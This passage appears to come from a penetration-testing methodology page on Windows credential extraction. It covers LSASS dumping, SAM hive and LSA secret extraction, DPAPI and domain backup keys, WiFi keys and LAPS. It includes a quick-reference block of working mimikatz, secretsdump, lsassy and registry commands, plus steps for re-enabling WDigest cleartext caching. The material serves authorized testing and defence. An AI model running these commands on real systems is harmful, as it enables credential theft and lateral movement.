| Windows LSASS | CVE-2026-26155 (CVSS 9.8) | Authenticated remote attacker reads sensitive data from LSASS memory; Windows 10 1607+ | Extends Phase 1 — remote LSASS read without a local dump |
| Windows LSASS | CVE-2026-20854 | Use-after-free RCE in LSASS; January 2026 Patch Tuesday | Code-execution primitive in the credential-store process itself |
| Windows LSASS | CVE-2026-40378 | Remote DoS against LSASS; July 2026 | DoS only — Microsoft explicitly says not a credential-theft route; do not over-report |
| PPL / RunAsPPL | PPLFault (no CVE; Elastic 2023–2026) | TOCTOU exploit via paging/cloud-files kernel driver; still works on some fully-patched builds per Elastic Feb 2026 | Phase 1 PPL bypass — confirm target build before attempting |
| Legacy LAPS | (design limitation) | `ms-Mcs-AdmPwd` attribute stored in cleartext in AD; any user with Read permission sees it | Phase 6 — check if legacy LAPS is still deployed alongside Windows LAPS |

Note: mimikatz, pypykatz, and Impacket have no CVEs in their own codebases (as of December 2026). The vulnerabilities are in the Windows components they interact with.

---

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to disprove. For each claim, record the method, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| LSASS memory is dumpable and contains recoverable credentials | RunAsPPL returns `0x00000005` on every dump method AND Credential Guard is running AND offline copies are unavailable |
| Local account hashes are extractable from the SAM hive | `reg save` denied AND no fallback copies exist AND remote secretsdump is blocked |
| A plaintext password exists in AutoLogon or LSA secrets | No `DefaultPassword` in registry or secretsdump output AND no service-account cleartext in LSA secrets |
| DPAPI blobs are decryptable with recovered keys | No master keys recovered (Phase 1 blocked + no password/hash available) AND domain backup keys not accessible |
| WDigest is caching cleartext passwords | `UseLogonCredential` absent or `0` AND no cleartext appears in `sekurlsa::wdigest` output |
| WiFi PSKs are recoverable | `netsh wlan show profiles` returns empty or key-clear is access-denied |
| Registry stores contain additional credentials | Generic `reg query /f password` and targeted VNC/PuTTY/SNMP queries return no credential values |
| LAPS passwords are readable with current privileges | `Get-LapsADPassword` returns access-denied or LAPS is not deployed |

The claims you can rarely close from outside: whether Credential Guard is functioning correctly at the hypervisor level (vs. reporting enabled but not enforcing), and whether domain DPAPI backup keys have been compromised by a prior attacker. Name these as residual risks.

---

## Quick reference

```
# Phase 0 — protection fingerprint
(Get-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Control\Lsa).RunAsPPL
(Get-CimInstance Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).SecurityServicesRunning
reg query HKLM\...\SecurityProviders\WDigest /v UseLogonCredential

# Phase 1 — LSASS
privilege::debug + sekurlsa::logonpasswords        ; live mimikatz
procdump/comsvcs MiniDump -> pypykatz lsa minidump ; offline LSASS
lsassy -d DOMAIN -u user -p pass 198.51.100.20    ; remote dump+parse

# Phase 2 — hives
reg save HKLM\sam|system|security -> impacket-secretsdump ... LOCAL
impacket-secretsdump 'user@198.51.100.20'          ; remote hives+secrets
pypykatz registry --sam sam.bak --security security.bak system.bak

# Phase 3 — AutoLogon
reg query "HKLM\...\Winlogon" /v DefaultPassword   ; direct check
lsadump::secrets / winPEAS / Seatbelt              ; automated

# Phase 4 — DPAPI
dpapi::cred|capi|chrome /in:... /sid:...           ; mimikatz per-blob
SharpDPAPI.exe triage                               ; automated sweep
impacket-dpapi masterkey|credential -file ...       ; offline
lsadump::backupkeys /system:<dc> /export            ; domain backup keys (mimikatz)
impacket-dpapi backupkeys --export -t user@DC       ; domain backup keys (impacket)

# Phase 5 — wireless
netsh wlan show profile key=clear                   ; WiFi PSKs

# Phase 6 — LAPS + registry
Get-LapsADPassword -Identity HOST -AsPlainText      ; Windows LAPS
reg query HKCU /f password /t REG_SZ /s             ; generic sweep
```

## Tool mapping (prose)

Mimikatz (gentilkiwi) is the live Swiss army knife — `sekurlsa` for LSASS, `lsadump` for SAM/LSA secrets and domain backup keys, `dpapi` for every blob flavor, `crypto` for certificate private-key patching; Invoke-Mimikatz is its in-memory PowerShell packaging. Pypykatz re-parses LSASS minidumps off-platform and handles registry hive parsing (`pypykatz registry`). Sysinternals procdump and the comsvcs.dll MiniDump `rundll32` one-liner acquire the dumps; Task Manager's "Create dump file" needs no tooling at all. Nanodump (Fortra) dumps LSASS via direct syscalls (SysWhispers2-based), bypassing userland API hooks — the detection signal is `UNKNOWN` in Sysmon's CallTrace field. Lsassy (hackndo) dumps AND parses LSASS remotely over SMB in one command, with selectable dump methods (comsvcs, procdump, nanodump, dumpert). Dumpert (Outflank) dumps LSASS via direct syscalls, skipping the standard minidump API hooks. PPLFault (Elastic/cvlabsio) and PPLBlade (BYOVD via `PROCEXP152.sys`) bypass RunAsPPL when authorized. Impacket's secretsdump handles hive triage both local-file (`LOCAL`) and remote; Impacket's dpapi module unlocks master keys and blobs offline, and `impacket-dpapi backupkeys` exports domain DPAPI backup keys. SharpDPAPI (SpecterOps/GhostPack) automates the full DPAPI triage — credentials, vaults, RDG files, certificates — in a single pass, with auto-SYSTEM-elevation for machine key access. winPEAS and Seatbelt surface AutoLogon and other registry credentials from low-privilege contexts. Evil-WinRM's shell is the usual delivery vehicle for `reg save` on Windows targets; `netsh` (native) reads wireless profiles. CrackMapExec/NetExec validates recovered credentials against additional hosts. Crack/pivot output feeds hashcat (NT hashes) and the pass-the-hash techniques covered in the [[ntlm]] unit.

## References

- Microsoft Learn: Credential Guard — https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/
- Microsoft Learn: Configuring Additional LSA Protection (RunAsPPL) — https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection
- Microsoft Learn: DPAPI Backup Keys on AD Domain Controllers — https://learn.microsoft.com/en-us/windows/win32/seccng/cng-dpapi-backup-keys-on-ad-domain-controllers
- Microsoft Learn: Windows LAPS Overview — https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview
- Microsoft Archive: KB2871997 and WDigest — https://learn.microsoft.com/es-es/archive/blogs/kfalde/kb2871997-and-wdigest-part-1
- Microsoft Blog: Detecting and Preventing LSASS Credential Dumping Attacks — https://www.microsoft.com/en-us/security/blog/2022/10/05/detecting-and-preventing-lsass-credential-dumping-attacks/
- NVD: CVE-2026-26155 (LSASS info disclosure) — https://nvd.nist.gov/vuln/detail/CVE-2026-26155
- Rapid7: CVE-2026-20854 (LSASS RCE) — https://www.rapid7.com/db/vulnerabilities/microsoft-windows-cve-2026-20854
- Elastic Security Labs: PPLFault — https://www.elastic.co/security-labs/forget-vulnerable-drivers-admin-is-all-you-need
- Elastic Security Labs: Inside Microsoft's Plan to Kill PPLFault — https://www.elastic.co/security-labs/inside-microsofts-plan-to-kill-pplfault
- PT Security: PPL Attack Vectors (June 2026) — https://dbugs.ptsecurity.com/news/windows-protected-process-light-ppl-attack-vectors-and-bypassing-protection-mechanisms-20260601
- Synacktiv: Windows Secrets Extraction — A Summary — https://synacktiv.com/publications/windows-secrets-extraction-a-summary
- Synacktiv: LSA Secrets — Revisiting Secretsdump — https://synacktiv.com/publications/lsa-secrets-revisiting-secretsdump
- SpecterOps: SharpDPAPI Triage — https://docs.specterops.io/ghostpack-docs/SharpDPAPI-mdx/commands/triage
- SpecterOps: SharpDPAPI Certificates — https://docs.specterops.io/ghostpack-docs/SharpDPAPI-mdx/commands/certificates.md
- Google Threat Intelligence: Recovering Active ADFS Signing Keys via Machine DPAPI — https://cloud.google.com/blog/topics/threat-intelligence/recovering-active-adfs-signing-keys-machine-dpapi/
- gentilkiwi: mimikatz wiki — https://github.com/gentilkiwi/mimikatz/wiki
- pypykatz wiki: Registry — https://github.com/skelsec/pypykatz/wiki/registry
- Elastic Detection: WDigest UseLogonCredential Modification — https://www.elastic.co/guide/en/security/8.16/prebuilt-rule-8-4-2-modification-of-wdigest-security-provider.html
- Black Hat Asia 2023: PPLdump Is Dead, Long Live PPLdump — https://i.blackhat.com/Asia-23/AS-23-Landau-PPLdump-Is-Dead-Long-Live-PPLdump.pdf
- Fortra/CoreSecurity: nanodump — https://www.coresecurity.com/core-labs/articles/nanodump-red-team-approach-minidumps
- Microsoft Support: KB5066470 — NTLMv1 Removal Timeline — https://support.microsoft.com/help/5066470

## Supplement (2026-11-13) — deltas from six2dez/pentest-book

Rewritten from six2dez/pentest-book (`post-exploitation/windows/README.md`, no license — rewritten with attribution), accessed 2026-11-13. Diff-first: LSASS dump/parse, hive `reg save`, LSA secrets, AutoLogon, DPAPI (incl. domain backup keys) and wireless were already the body of this page — the deltas below.

**S1. Hive fallback locations when `reg save` is blocked or watched.** The locked-live hives have stale copies scattered on disk that need no registry API at all: `C:\Windows\repair\SAM` (and `SYSTEM`/`SECURITY`/`software` beside it), `C:\Windows\System32\config\RegBack\*` (the registry's own backup dir), and the `*.sav` files in `C:\Windows\system32\config\` — any pair (hive + SYSTEM of roughly matching vintage) feeds Phase 2's offline secretsdump. Older is often good enough for local accounts that never rotate.

**S2. WDigest — the cleartext gate you can reopen.** On Windows 8.1+/Server 2012 R2+ WDigest no longer stores plaintext in LSASS by default; with admin, setting `HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest\UseLogonCredential` (DWORD) to `1` restores plaintext caching for every FUTURE logon on the box — set it, wait for a real user/service logon, dump again (mimikatz `sekurlsa::wdigest` reads them). Equally useful read-only: a box where that value is already `1` is a host where someone enabled legacy behavior (or a prior attacker did — itself reportable).

**S3. Small registry stores the triage table missed.** VNC installs keep their connection password in the registry (`HKCU\Software\ORL\WinVNC3\Password` for the classic WinVNC line — a reversible encoding, not a hash); PuTTY's `HKCU\Software\SimonTatham\PuTTY\Sessions` tree stores per-session config including proxy credentials where deployments used them; SNMP parameters live under `HKLM\SYSTEM\CurrentControlSet\Services\SNMP` (community strings in some agents). One `reg query HKCU /f password /t REG_SZ /s` and the HKLM twin is the generic net that catches all three plus Phase 3's AutoLogon.

**S4. Acquisition tool deltas.** lsassy (hackndo) parses LSASS dumps AND pulls them remotely over SMB in one command (`lsassy example.com/user:'Password123!'@198.51.100.20`) — the remote-hive equivalent for LSASS, natural pairing with secretsdump. Dumpert (Outflank) dumps LSASS via direct syscalls, skipping the standard minidump APIs endpoint security hooks. Both belong on the acquisition list next to procdump/comsvcs when the target has telemetry on the classic paths.
